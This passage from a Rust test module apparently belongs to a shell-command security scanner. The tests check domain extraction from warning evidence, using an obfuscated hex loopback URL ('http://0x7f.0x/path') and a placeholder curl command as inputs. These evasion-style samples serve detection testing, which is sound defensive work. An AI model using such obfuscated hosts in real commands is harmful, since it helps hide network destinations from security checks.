            &command,
            &[],
            &urls,
        );
        let recorded = load("contextual-warning-fixture");
        assert_eq!(recorded.events.len(), 1);
        assert_eq!(recorded.events[0].domains, ["0x7f.0x", "127.0.0.0"]);
        record_outcome("raw-warning-fixture", &[&finding], &[], &command, &[]);
        let raw_recorded = load("raw-warning-fixture");
        assert_eq!(raw_recorded.events.len(), 1);
        assert_eq!(raw_recorded.events[0].domains, ["127.0.0.0"]);
    }

    #[test]
    fn contextual_domains_use_generic_fallback_only_for_unassociated_evidence() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let raw = "http://0x7f.0x/path";
        let evidence = vec![Evidence::Url { raw: raw.into() }];
        let other = extract_urls("curl https://unrelated.example/x", ShellType::Posix);
        assert_eq!(
            extract_domains_from_evidence_with_urls(&evidence, &other),
            extract_domains_from_evidence(&evidence)
        );
        let hostless = ExtractedUrl {
            raw: raw.into(),
            parsed: crate::parse::UrlLike::Unparsed {
                raw: raw.into(),
                raw_host: None,
                raw_path: None,
            },
            segment_index: 0,
            in_sink_context: false,
        };
        assert!(extract_domains_from_evidence_with_urls(&evidence, &[hostless]).is_empty());
    }
}
